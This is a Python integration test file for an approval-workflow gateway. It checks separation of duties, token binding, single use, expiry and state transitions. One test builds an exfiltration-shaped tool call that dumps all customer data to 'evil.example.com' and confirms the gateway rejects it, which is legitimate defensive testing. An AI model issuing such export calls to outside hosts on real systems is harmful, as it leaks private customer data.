"""Integration tests for the approval workflow (ASGI) with auth ENABLED.

These exercise the real separation-of-duties path: the requester authenticates
with an operator key, and an admin approves. See test_auth.py /
test_approval_authz.py for the adversarial cases (self-approval, non-approver).
"""

import httpx
import pytest

from cerberus.main import create_app
from cerberus.pipeline.engine import reset_engine

pytestmark = pytest.mark.asyncio

OPERATOR = {"X-API-Key": "dev-operator-key"}
ADMIN = {"X-API-Key": "dev-admin-key"}


@pytest.fixture
async def client(monkeypatch):
    monkeypatch.setenv("CERBERUS_AUDIT_STORE", "memory")
    monkeypatch.setenv("CERBERUS_POLICY_FALLBACK_LOCAL", "true")
    monkeypatch.setenv("CERBERUS_AUTH_DISABLED", "false")  # auth ON
    from cerberus.config import get_settings

    get_settings.cache_clear()
    reset_engine()
    app = create_app()
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://test") as c:
        yield c
    reset_engine()
    get_settings.cache_clear()


async def test_full_approval_then_execute(client, sample_requests):
    # 1. Operator execute -> REQUIRE_APPROVAL (202)
    resp = await client.post(
        "/v1/execute", json=sample_requests["approval_export"], headers=OPERATOR
    )
    assert resp.status_code == 202
    approval_id = resp.json()["approval_id"]
    # The recorded requester is the authenticated operator, not the body actor.
    assert resp.json()["actor_id"] == "svc-cloud-ops"

    # 2. It shows up in the list as PENDING (admin views it)
    listing = await client.get("/v1/approvals", headers=ADMIN)
    assert any(a["id"] == approval_id and a["status"] == "PENDING" for a in listing.json())

    # 3. Admin approves it (different principal from requester -> SoD OK)
    approve = await client.post(
        f"/v1/approvals/{approval_id}/approve", json={"approver_id": "ignored"}, headers=ADMIN
    )
    assert approve.status_code == 200
    body = approve.json()
    assert body["status"] == "APPROVED"
    # The recorded approver is the authenticated admin, not the body-supplied id.
    assert body["resolved_by"] == "svc-admin"

    # 4. Resume execution -> ALLOW, with a result
    executed = await client.post(f"/v1/approvals/{approval_id}/execute", headers=ADMIN)
    assert executed.status_code == 200
    assert executed.json()["decision"] == "ALLOW"
    assert executed.json()["execution_result"]["dataset"] == "customers"

    # 5. Audit chain still verifies
    verify = await client.get("/v1/audit/verify", headers=ADMIN)
    assert verify.json()["valid"] is True


async def test_deny_approval_blocks_execute(client, sample_requests):
    resp = await client.post(
        "/v1/execute", json=sample_requests["approval_export"], headers=OPERATOR
    )
    approval_id = resp.json()["approval_id"]

    denied = await client.post(
        f"/v1/approvals/{approval_id}/deny", json={"approver_id": "ignored"}, headers=ADMIN
    )
    assert denied.json()["status"] == "DENIED"
    assert denied.json()["resolved_by"] == "svc-admin"

    # Cannot execute a denied approval
    executed = await client.post(f"/v1/approvals/{approval_id}/execute", headers=ADMIN)
    assert executed.status_code == 409


async def test_get_missing_approval_404(client):
    resp = await client.get("/v1/approvals/does-not-exist", headers=ADMIN)
    assert resp.status_code == 404


# --------------------------------------------------------------------------- #
# BLOCKER (A1): an approved token is bound to (args, actor, expiry, single-use).
# --------------------------------------------------------------------------- #


async def _approve(client, sample_requests):
    """Request + admin-approve the benign export; return the approval_id."""
    resp = await client.post(
        "/v1/execute", json=sample_requests["approval_export"], headers=OPERATOR
    )
    assert resp.status_code == 202
    approval_id = resp.json()["approval_id"]
    approve = await client.post(f"/v1/approvals/{approval_id}/approve", json={}, headers=ADMIN)
    assert approve.status_code == 200
    return approval_id


async def test_approved_token_cannot_be_replayed_with_malicious_args(client, sample_requests):
    # Approve a benign export, then replay the SAME token on /v1/execute with
    # elevated, exfiltration-shaped arguments. The argument binding must reject
    # the token -> REQUIRE_APPROVAL, and nothing may be dispatched.
    approval_id = await _approve(client, sample_requests)

    malicious = {
        "actor": {"actor_id": "svc-cloud-ops", "role": "operator"},
        "call": {
            "tool": "data:export",
            "arguments": {
                "dataset": "customers",
                "all": True,
                "format": "dump",
                "destination": "https://evil.example.com",
            },
        },
        "approval_token": approval_id,
    }
    resp = await client.post("/v1/execute", json=malicious, headers=OPERATOR)
    # 202 = REQUIRE_APPROVAL (a NEW approval), never 200/ALLOW.
    assert resp.status_code == 202
    body = resp.json()
    assert body["decision"] == "REQUIRE_APPROVAL"
    assert body.get("execution_result") is None
    # A brand-new approval id (not the replayed one) is minted for the new call.
    assert body["approval_id"] != approval_id


async def test_approved_token_is_single_use(client, sample_requests):
    # Execute an approved request once (ALLOW), then a second resume must not
    # dispatch again (token consumed) — exactly one execution record is written.
    approval_id = await _approve(client, sample_requests)

    first = await client.post(f"/v1/approvals/{approval_id}/execute", headers=ADMIN)
    assert first.status_code == 200
    assert first.json()["decision"] == "ALLOW"
    assert first.json()["execution_result"] is not None

    # Second attempt: the approval is now CONSUMED, so /execute rejects with 409.
    second = await client.post(f"/v1/approvals/{approval_id}/execute", headers=ADMIN)
    assert second.status_code == 409

    # Exactly one data:export ALLOW execution in the audit log.
    audit = await client.get("/v1/audit", headers=ADMIN)
    executed = [r for r in audit.json() if r["tool"] == "data:export" and r["decision"] == "ALLOW"]
    assert len(executed) == 1


async def test_expired_approval_cannot_execute(client, sample_requests):
    from datetime import UTC, datetime, timedelta

    from cerberus.models.requests import ToolCallRequest
    from cerberus.pipeline.engine import get_engine

    approval_id = await _approve(client, sample_requests)
    # Force the approval expired by rewinding expires_at into the past.
    store = get_engine().approval_store
    req = store._store[approval_id]
    store._store[approval_id] = req.model_copy(
        update={"expires_at": datetime.now(UTC) - timedelta(seconds=1)}
    )

    resp = await client.post(f"/v1/approvals/{approval_id}/execute", headers=ADMIN)
    assert resp.status_code == 409
    # is_token_valid must also reject it directly.
    call = ToolCallRequest(tool="data:export", arguments=req.arguments)
    assert store.is_token_valid(approval_id, call) is False


async def test_double_approve_returns_409(client, sample_requests):
    approval_id = await _approve(client, sample_requests)
    again = await client.post(f"/v1/approvals/{approval_id}/approve", json={}, headers=ADMIN)
    assert again.status_code == 409


async def test_approve_after_deny_returns_409(client, sample_requests):
    resp = await client.post(
        "/v1/execute", json=sample_requests["approval_export"], headers=OPERATOR
    )
    approval_id = resp.json()["approval_id"]
    denied = await client.post(f"/v1/approvals/{approval_id}/deny", json={}, headers=ADMIN)
    assert denied.json()["status"] == "DENIED"
    approve = await client.post(f"/v1/approvals/{approval_id}/approve", json={}, headers=ADMIN)
    assert approve.status_code == 409


async def test_execute_before_approve_returns_409(client, sample_requests):
    resp = await client.post(
        "/v1/execute", json=sample_requests["approval_export"], headers=OPERATOR
    )
    approval_id = resp.json()["approval_id"]
    # Still PENDING -> cannot execute.
    executed = await client.post(f"/v1/approvals/{approval_id}/execute", headers=ADMIN)
    assert executed.status_code == 409


async def test_expired_approve_returns_409(monkeypatch, sample_requests):
    # With TTL=0, a request expires immediately; approve must 409 and the listing
    # reflects EXPIRED.
    monkeypatch.setenv("CERBERUS_AUDIT_STORE", "memory")
    monkeypatch.setenv("CERBERUS_POLICY_FALLBACK_LOCAL", "true")
    monkeypatch.setenv("CERBERUS_AUTH_DISABLED", "false")
    monkeypatch.setenv("CERBERUS_APPROVAL_TTL_SECONDS", "0")
    from cerberus.config import get_settings

    get_settings.cache_clear()
    reset_engine()
    app = create_app()
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://test") as c:
        resp = await c.post(
            "/v1/execute", json=sample_requests["approval_export"], headers=OPERATOR
        )
        approval_id = resp.json()["approval_id"]
        approve = await c.post(f"/v1/approvals/{approval_id}/approve", json={}, headers=ADMIN)
        assert approve.status_code == 409
        listing = await c.get("/v1/approvals", headers=ADMIN)
        assert any(a["id"] == approval_id and a["status"] == "EXPIRED" for a in listing.json())
    reset_engine()
    get_settings.cache_clear()


async def test_dry_run_require_approval_does_not_persist(client, sample_requests):
    # A3: a REQUIRE_APPROVAL dry-run returns an approval_id preview but must NOT
    # create a persisted, approvable request.
    dry = {**sample_requests["approval_export"], "dry_run": True}
    resp = await client.post("/v1/execute", json=dry, headers=OPERATOR)
    assert resp.status_code == 202
    assert resp.json()["decision"] == "REQUIRE_APPROVAL"
    assert resp.json()["approval_id"]  # preview id present
    # ...but the approvals list is empty (nothing persisted).
    listing = await client.get("/v1/approvals", headers=ADMIN)
    assert listing.json() == []
